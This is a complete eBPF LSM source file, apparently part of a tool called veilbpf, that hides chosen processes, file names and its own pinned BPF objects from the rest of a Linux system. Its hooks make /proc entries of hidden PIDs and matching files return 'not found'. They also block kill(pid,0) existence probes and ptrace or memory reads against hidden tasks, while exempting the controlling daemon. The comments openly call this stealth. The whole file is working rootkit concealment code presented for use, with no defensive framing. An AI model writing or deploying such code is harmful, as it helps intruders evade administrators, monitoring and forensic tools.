// SPDX-License-Identifier: GPL-2.0
// veilbpf LSM companion: hide /proc/<pid>... and hidden basenames from open/stat
// Requires CONFIG_BPF_LSM=y, "bpf" in the boot lsm= list and kernel BTF.
#include "vmlinux.h"
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>
#include <bpf/bpf_core_read.h>

#ifndef PROC_SUPER_MAGIC
#define PROC_SUPER_MAGIC 0x9fa0
#endif

struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 8192);
	__type(key, __u32);
	__type(value, __u8);
} hidden_pids SEC(".maps");

/* cfg: [2] = daemon tgid (bypass all filters for the daemon itself) */
struct {
	__uint(type, BPF_MAP_TYPE_ARRAY);
	__uint(max_entries, 4);
	__type(key, __u32);
	__type(value, __u64);
} cfg SEC(".maps");

struct {
	__uint(type, BPF_MAP_TYPE_HASH);
	__uint(max_entries, 1024);
	__type(key, __u64);
	__type(value, __u8);
} names SEC(".maps");

struct lsm_pin_path {
	char s[64];
};

/* path prefix of the bpffs pin directory (stealth: hide pins) */
struct {
	__uint(type, BPF_MAP_TYPE_ARRAY);
	__uint(max_entries, 1);
	__type(key, __u32);
	__type(value, struct lsm_pin_path);
} pinpath SEC(".maps");

/* 0 file_open, 1 dpfail, 2 dpok, 3 denied, 4 getattr, 5 gdpfail, 6 gdpok,
 * 7 gdenied, 8 name_open, 9 name_getattr */
struct {
	__uint(type, BPF_MAP_TYPE_ARRAY);
	__uint(max_entries, 12);
	__type(key, __u32);
	__type(value, __u64);
} stats SEC(".maps");

char LICENSE[] SEC("license") = "GPL";

static __always_inline void bump(__u32 i, __u64 v)
{
	__u64 *p = bpf_map_lookup_elem(&stats, &i);

	if (p)
		*p += v;
}

/* returns 1 if path is "/proc/<hidden_pid>[/...]" (fallback when procfs
 * superblock detection is unavailable) */
static __always_inline int match_proc_path_prefix(const char *path)
{
	unsigned long long v = 0;
	int digits = 0, pos = 6;

	if (path[0] != '/' || path[1] != 'p' || path[2] != 'r' ||
	    path[3] != 'o' || path[4] != 'c' || path[5] != '/')
		return 0;
	while (digits < 10) {
		unsigned char ch = (unsigned char)path[pos + digits];

		if (ch < '0' || ch > '9')
			break;
		v = v * 10 + (ch - '0');
		digits++;
	}
	if (digits == 0 || v == 0 || v > 0xffffffffULL)
		return 0;
	{
		unsigned char nx = (unsigned char)path[pos + digits];
		__u32 key = (__u32)v;

		if (nx != 0 && nx != '/')
			return 0;
		return bpf_map_lookup_elem(&hidden_pids, &key) != 0;
	}
}

/* generic component scan for procfs paths, including bind mounts such as
 * /tmp/p/<pid>/status (identified by PROC_SUPER_MAGIC on the superblock).
 * Fully unrolled flat scan: bounded nested loops blow up the verifier. */
static __always_inline int match_proc_path_any(const char *path)
{
	__u32 v = 0;
	int digits = 0;
	int ok = 1;

#pragma unroll
	for (int i = 0; i < 120; i++) {
		unsigned char ch = (unsigned char)path[i];

		if (ch == 0 || ch == '/') {
			if (digits > 0 && ok && v > 0 && v != 0xffffffffU &&
			    bpf_map_lookup_elem(&hidden_pids, &v))
				return 1;
			if (ch == 0)
				return 0;
			v = 0;
			digits = 0;
			ok = 1;
		} else if (ch >= '0' && ch <= '9') {
			if (digits < 10) {
				v = v * 10 + (ch - '0');
				digits++;
			} else {
				ok = 0;
				digits = 10;
			}
		} else {
			ok = 0;
		}
	}
	return 0;
}

static __always_inline int match_proc_path(const char *path, int is_procfs)
{
	if (is_procfs)
		return match_proc_path_any(path);
	return match_proc_path_prefix(path);
}

static __always_inline int task_is_hidden(struct task_struct *p)
{
	__u32 tgid, pid;

	if (!p)
		return 0;
	tgid = BPF_CORE_READ(p, tgid);
	if (tgid && bpf_map_lookup_elem(&hidden_pids, &tgid))
		return 1;
	pid = BPF_CORE_READ(p, pid);
	if (pid && pid != tgid && bpf_map_lookup_elem(&hidden_pids, &pid))
		return 1;
	return 0;
}

/* hash of basename (segment after last '/') of d_path output; constant-offset
 * loads only, same h = h*131 + c up to 48 bytes as veilbpf.bpf.c */
#define MIX_BYTE(c) do { \
	unsigned char __c = (unsigned char)(c); \
	if (__c == 0) \
		return h; \
	if (__c == '/') { \
		h = 0; \
		n = 0; \
	} else if (n < 48) { \
		h = h * 131 + __c; \
		n++; \
	} \
} while (0)

#define MIX_WORD(off) do { \
	__u64 __w; \
	__builtin_memcpy(&__w, path + (off), 8); \
	MIX_BYTE(__w); \
	MIX_BYTE(__w >> 8); \
	MIX_BYTE(__w >> 16); \
	MIX_BYTE(__w >> 24); \
	MIX_BYTE(__w >> 32); \
	MIX_BYTE(__w >> 40); \
	MIX_BYTE(__w >> 48); \
	MIX_BYTE(__w >> 56); \
} while (0)

static __always_inline __u64 basename_hash(const char *path)
{
	__u64 h = 0;
	int n = 0;

	MIX_WORD(0); MIX_WORD(8); MIX_WORD(16); MIX_WORD(24);
	MIX_WORD(32); MIX_WORD(40); MIX_WORD(48); MIX_WORD(56);
	MIX_WORD(64); MIX_WORD(72); MIX_WORD(80); MIX_WORD(88);
	MIX_WORD(96); MIX_WORD(104); MIX_WORD(112); MIX_WORD(120);
	return h;
}

static __always_inline int hidden_basename(const char *path)
{
	__u64 h = basename_hash(path);

	return h && bpf_map_lookup_elem(&names, &h);
}

static __always_inline int match_pin_path(const char *path)
{
	__u32 k = 0;
	struct lsm_pin_path *pp = bpf_map_lookup_elem(&pinpath, &k);
	int matched = 1, i;

	if (!pp || pp->s[0] != '/')
		return 0;
#pragma unroll
	for (i = 0; i < 63; i++) {
		unsigned char c = (unsigned char)pp->s[i];

		if (!c)
			break;
		if ((unsigned char)path[i] != c) {
			matched = 0;
			break;
		}
	}
	if (!matched)
		return 0;
	return path[i] == 0 || path[i] == '/';
}

static __always_inline int is_daemon(void)
{
	__u32 k2 = 2;
	__u64 *dp = bpf_map_lookup_elem(&cfg, &k2);

	return dp && *dp != 0 &&
	       (__u32)(bpf_get_current_pid_tgid() >> 32) == (__u32)*dp;
}

SEC("lsm/file_open")
int BPF_PROG(hide_file_open, struct file *file)
{
	char path[128];
	long n;

	if (is_daemon())
		return 0;
	bump(0, 1);
	n = bpf_d_path(&file->f_path, path, sizeof(path));
	if (n < 0) {
		bump(1, 1);
		return 0;
	}
	bump(2, 1);
	{
		long magic = 0;
		int is_procfs;

		BPF_CORE_READ_INTO(&magic, file, f_inode, i_sb, s_magic);
		is_procfs = (magic == PROC_SUPER_MAGIC);
		if (match_proc_path(path, is_procfs)) {
			bump(3, 1);
			return -2; /* -ENOENT */
		}
	}
	if (match_pin_path(path)) {
		bump(3, 1);
		return -2;
	}
	if (hidden_basename(path)) {
		bump(8, 1);
		return -2;
	}
	return 0;
}

SEC("lsm/inode_getattr")
int BPF_PROG(hide_inode_getattr, const struct path *path)
{
	char buf[128];
	long n;

	if (is_daemon())
		return 0;
	bump(4, 1);
	n = bpf_d_path((struct path *)path, buf, sizeof(buf));
	if (n < 0) {
		bump(5, 1);
		return 0;
	}
	bump(6, 1);
	{
		long magic = 0;
		int is_procfs;

		BPF_CORE_READ_INTO(&magic, path, dentry, d_sb, s_magic);
		is_procfs = (magic == PROC_SUPER_MAGIC);
		if (match_proc_path(buf, is_procfs)) {
			bump(7, 1);
			return -2; /* -ENOENT */
		}
	}
	if (match_pin_path(buf)) {
		bump(7, 1);
		return -2;
	}
	if (hidden_basename(buf)) {
		bump(9, 1);
		return -2;
	}
	return 0;
}

SEC("lsm/task_kill")
int BPF_PROG(hide_task_kill, struct task_struct *p, struct kernel_siginfo *info,
	     int sig, const struct cred *cred)
{
	if (is_daemon())
		return 0;
	/* Deny existence probes (kill(pid, 0)) without touching real signals.
	 * IMPORTANT: never return -ESRCH from this hook. kill_pid_info() in
	 * kernel/signal.c treats -ESRCH from security_task_kill() as a "pid
	 * unhashed in between" race and retries forever, spinning in kernel.
	 * Real signals (SIGTERM/SIGKILL) are allowed so cleanup and
	 * veilbpf stop still work. */
	if (sig == 0 && task_is_hidden(p))
		return -1; /* -EPERM */
	return 0;
}

SEC("lsm/ptrace_access_check")
int BPF_PROG(hide_ptrace_access_check, struct task_struct *child,
	     unsigned int mode)
{
	if (is_daemon())
		return 0;
	if (task_is_hidden(child))
		/* blocks ptrace, process_vm_readv, kcmp and pidfd_getfd */
		return -1; /* -EPERM */
	return 0;
}
